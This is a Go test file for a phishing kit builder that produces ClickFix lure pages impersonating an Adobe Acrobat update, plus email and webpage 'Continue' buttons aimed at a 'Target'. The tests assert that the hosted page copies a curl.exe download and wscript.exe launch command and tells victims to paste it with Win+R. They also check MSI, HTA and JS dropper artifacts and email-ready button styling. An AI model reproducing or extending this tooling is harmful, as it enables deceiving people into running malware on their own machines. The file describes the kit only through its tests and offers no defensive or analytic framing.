package kit_test

import (
	"encoding/json"
	"html"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/rockss111/singnedbuilder/internal/kit"
)

var routeOperatorSnippets = []string{
	"button-webpage-a.html",
	"button-email-a.html",
	"button-webpage-b.html",
	"button-email-b.html",
}

// Issue #17 (ADR-0008): enabled builds emit the hosted persona-named Continue
// ClickFix page plus Operator-facing webpage/email button snippets for routes
// a and b. Disabled builds emit none of them and keep the exact legacy upload
// list; only hosted artifacts are in ServerFiles/manifest.
func TestEnabledBuildEmitsHostedContinuePageAndOperatorButtonSnippets(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	base := "https://updates.example-host.net"

	disabledDir := filepath.Join(t.TempDir(), "kit-disabled")
	disabledRes, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: base,
		OutDir:        disabledDir,
	})
	if err != nil {
		t.Fatalf("disabled Build: %v", err)
	}
	for _, rel := range append([]string{
		filepath.Join("site", "AdobeAcrobatUpdate.js"),
		filepath.Join("site", "AdobeAcrobatUpdateContinue.html"),
	}, routeOperatorSnippets...) {
		if _, statErr := os.Stat(filepath.Join(disabledDir, rel)); !os.IsNotExist(statErr) {
			t.Errorf("disabled build emitted %s: %v", rel, statErr)
		}
	}
	if len(disabledRes.OperatorFiles) != 0 {
		t.Errorf("disabled Result.OperatorFiles = %v, want none", disabledRes.OperatorFiles)
	}

	enabledDir := filepath.Join(t.TempDir(), "kit-enabled")
	res, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: base,
		OutDir:        enabledDir,
		JSDropper:     true,
	})
	if err != nil {
		t.Fatalf("enabled Build: %v", err)
	}

	wantServerFiles := []string{
		"index.html",
		"AdobeAcrobatUpdate.hta",
		"AdobeAcrobatUpdate.msi",
		"AdobeAcrobatUpdate.ico",
		"AdobeAcrobatUpdate.js",
		"AdobeAcrobatUpdateContinue.html",
	}
	if !reflect.DeepEqual(res.ServerFiles, wantServerFiles) {
		t.Errorf("enabled Result.ServerFiles = %v, want %v", res.ServerFiles, wantServerFiles)
	}
	if !reflect.DeepEqual(res.OperatorFiles, routeOperatorSnippets) {
		t.Errorf("enabled Result.OperatorFiles = %v, want %v", res.OperatorFiles, routeOperatorSnippets)
	}
	for _, name := range wantServerFiles {
		if _, statErr := os.Stat(filepath.Join(enabledDir, "site", name)); statErr != nil {
			t.Errorf("enabled hosted artifact site/%s missing: %v", name, statErr)
		}
	}
	for _, name := range routeOperatorSnippets {
		if _, statErr := os.Stat(filepath.Join(enabledDir, name)); statErr != nil {
			t.Errorf("enabled Operator snippet %s missing: %v", name, statErr)
		}
		if _, statErr := os.Stat(filepath.Join(enabledDir, "site", name)); !os.IsNotExist(statErr) {
			t.Errorf("Operator snippet %s was staged under site/: %v", name, statErr)
		}
	}

	manifestRaw, err := os.ReadFile(filepath.Join(enabledDir, "manifest.json"))
	if err != nil {
		t.Fatal(err)
	}
	var manifest struct {
		ServerFiles []string `json:"serverFiles"`
	}
	if err := json.Unmarshal(manifestRaw, &manifest); err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(manifest.ServerFiles, wantServerFiles) {
		t.Errorf("enabled manifest serverFiles = %v, want %v", manifest.ServerFiles, wantServerFiles)
	}
	for _, snippet := range routeOperatorSnippets {
		if strings.Contains(string(manifestRaw), snippet) {
			t.Errorf("manifest/serverFiles listed Operator-facing snippet %q", snippet)
		}
	}
}

// The hosted Continue ClickFix page gives the Target the route-(b) copy
// button: it copies the battery-validated curl.exe download + wscript.exe
// launch command and shows the Win+R paste step. The default button label is
// the editable literal Continue.
func TestContinuePageCopiesRouteBCommandAndGivesWinRPasteInstructions(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	base := "https://updates.example-host.net"
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: base,
		OutDir:        outDir,
		JSDropper:     true,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	pageRaw, err := os.ReadFile(filepath.Join(outDir, "site", "AdobeAcrobatUpdateContinue.html"))
	if err != nil {
		t.Fatal(err)
	}
	page := string(pageRaw)
	decoded := html.UnescapeString(page)
	wantCmd := `cmd.exe /c curl.exe -fsSL -o "%TEMP%\AdobeAcrobatUpdate.js" "` + base +
		`/AdobeAcrobatUpdate.js" && wscript.exe "%TEMP%\AdobeAcrobatUpdate.js"`
	if !strings.Contains(decoded, wantCmd) {
		t.Errorf("Continue page does not carry the route-(b) command %q:\n%s", wantCmd, decoded)
	}
	lower := strings.ToLower(decoded)
	for _, banned := range []string{"bitsadmin", "certutil", "esentutl"} {
		if strings.Contains(lower, banned) {
			t.Errorf("route-(b) command uses non-validated fetcher %q", banned)
		}
	}
	if !strings.Contains(page, `onclick="copyCmd()">Continue</button>`) {
		t.Errorf("Continue page lacks the default Continue copy button:\n%s", page)
	}
	if strings.Count(page, ">Continue</") != 1 {
		t.Errorf("Continue label is not a single editable button label on the page:\n%s", page)
	}
	// Win+R paste instructions accompany the copy action.
	for _, want := range []string{"win+r", "paste", "press enter"} {
		if !strings.Contains(lower, want) {
			t.Errorf("Continue page lacks Win+R paste instruction %q:\n%s", want, page)
		}
	}
}

// Operator-facing button snippets are ready HTML for routes a and b:
// route (a) links to the hosted standalone JS Dropper, route (b) links to
// the hosted Continue page, and both email variants are inline-styled anchors
// because email clients strip scripts. The default label Continue stays an
// editable text literal in every snippet.
func TestButtonSnippetsLinkRoutesAAndBStyledForEmail(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	base := "https://updates.example-host.net"
	outDir := filepath.Join(t.TempDir(), "kit")

	if _, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: base,
		OutDir:        outDir,
		JSDropper:     true,
	}); err != nil {
		t.Fatalf("Build: %v", err)
	}

	jsURL := base + "/AdobeAcrobatUpdate.js"
	continueURL := base + "/AdobeAcrobatUpdateContinue.html"
	snippets := map[string]string{
		"button-webpage-a.html": jsURL,
		"button-email-a.html":   jsURL,
		"button-webpage-b.html": continueURL,
		"button-email-b.html":   continueURL,
	}
	for name, href := range snippets {
		raw, err := os.ReadFile(filepath.Join(outDir, name))
		if err != nil {
			t.Fatalf("reading snippet %s: %v", name, err)
		}
		text := string(raw)
		if !strings.Contains(text, `href="`+href+`"`) {
			t.Errorf("%s does not link %q:\n%s", name, href, text)
		}
		if !strings.Contains(text, `>Continue</a>`) {
			t.Errorf("%s lacks the editable default Continue label:\n%s", name, text)
		}
		if !strings.Contains(text, `<a `) {
			t.Errorf("%s is not an anchor button:\n%s", name, text)
		}
		if strings.Contains(text, "<script") {
			t.Errorf("%s carries inline script; email clients strip scripts:\n%s", name, text)
		}
	}
	// Email variants are inline-styled anchors shaped as buttons.
	for _, name := range []string{"button-email-a.html", "button-email-b.html"} {
		raw, err := os.ReadFile(filepath.Join(outDir, name))
		if err != nil {
			t.Fatal(err)
		}
		text := strings.ToLower(string(raw))
		for _, want := range []string{"style=", "display:inline-block", "padding", "background"} {
			if !strings.Contains(text, want) {
				t.Errorf("email snippet %s lacks button styling %q:\n%s", name, want, string(raw))
			}
		}
	}
	// Route (a)'s link goes to the standalone JS Dropper; it must not be
	// redirected to the Continue page for route (b).
	for _, name := range []string{"button-webpage-a.html", "button-email-a.html"} {
		raw, err := os.ReadFile(filepath.Join(outDir, name))
		if err != nil {
			t.Fatal(err)
		}
		if strings.Contains(string(raw), "Continue.html") {
			t.Errorf("route-(a) snippet %s links the route-(b) page", name)
		}
	}
}

// Enabling JS Dropper is additive: the existing click-fix artifacts stay
// byte-for-byte unchanged alongside the new route artifacts.
func TestEnabledBuildKeepsExistingClickFixArtifactsUnchanged(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	base := "https://updates.example-host.net"
	disabledDir := filepath.Join(t.TempDir(), "kit-disabled")
	enabledDir := filepath.Join(t.TempDir(), "kit-enabled")

	req := kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: base,
	}
	disabled := req
	disabled.OutDir = disabledDir
	if _, err := kit.Build(disabled); err != nil {
		t.Fatalf("disabled Build: %v", err)
	}
	enabled := req
	enabled.OutDir = enabledDir
	enabled.JSDropper = true
	if _, err := kit.Build(enabled); err != nil {
		t.Fatalf("enabled Build: %v", err)
	}

	for _, rel := range []string{
		filepath.Join("site", "index.html"),
		filepath.Join("site", "AdobeAcrobatUpdate.hta"),
		filepath.Join("site", "AdobeAcrobatUpdate.msi"),
		filepath.Join("site", "AdobeAcrobatUpdate.ico"),
		"install-command.txt",
		"lure-setup-completion.txt",
		"lure-verify-to-continue.txt",
		"microsoft-submission.txt",
	} {
		before, err := os.ReadFile(filepath.Join(disabledDir, rel))
		if err != nil {
			t.Fatalf("disabled artifact %s: %v", rel, err)
		}
		after, err := os.ReadFile(filepath.Join(enabledDir, rel))
		if err != nil {
			t.Fatalf("enabled artifact %s: %v", rel, err)
		}
		if string(before) != string(after) {
			t.Errorf("existing click-fix artifact %s changed when JS Dropper enabled", rel)
		}
	}
}

// Plaintext button/page/snippet labels are Target-visible and join the
// forbidden-string scan. A leak in the new label rejects the enabled build
// atomically: a fresh nested OutDir stays absent with no staging residue.
func TestContinueButtonLabelIsForbiddenScannedAndRejectedAtomically(t *testing.T) {
	msiPath, _ := fakeMSI(t)
	root := t.TempDir()
	outDir := filepath.Join(root, "kit")

	_, err := kit.Build(kit.Request{
		PayloadPath:   msiPath,
		Persona:       "adobe",
		ServerBaseURL: "https://updates.example-host.net",
		OutDir:        outDir,
		JSDropper:     true,
		TenantStrings: []string{"Continue"},
	})
	if err == nil {
		t.Fatal("Build accepted enabled route artifacts whose Continue labels leak a forbidden string")
	}
	if !strings.Contains(err.Error(), "forbidden") {
		t.Errorf("error does not report forbidden leak: %v", err)
	}
	for _, want := range []string{
		filepath.Join("site", "AdobeAcrobatUpdateContinue.html"),
		"button-webpage-a.html",
		"button-email-b.html",
	} {
		if !strings.Contains(err.Error(), want) {
			t.Errorf("forbidden-string error %v does not name leaking route artifact %q", err, want)
		}
	}
	if _, statErr := os.Stat(outDir); !os.IsNotExist(statErr) {
		t.Fatalf("rejected enabled Build left partial output at %s (stat err: %v)", outDir, statErr)
	}
	entries, readErr := os.ReadDir(root)
	if readErr != nil {
		t.Fatalf("reading output parent: %v", readErr)
	}
	if len(entries) != 0 {
		t.Fatalf("rejected enabled Build left artifacts in output parent: %v", entries)
	}
}
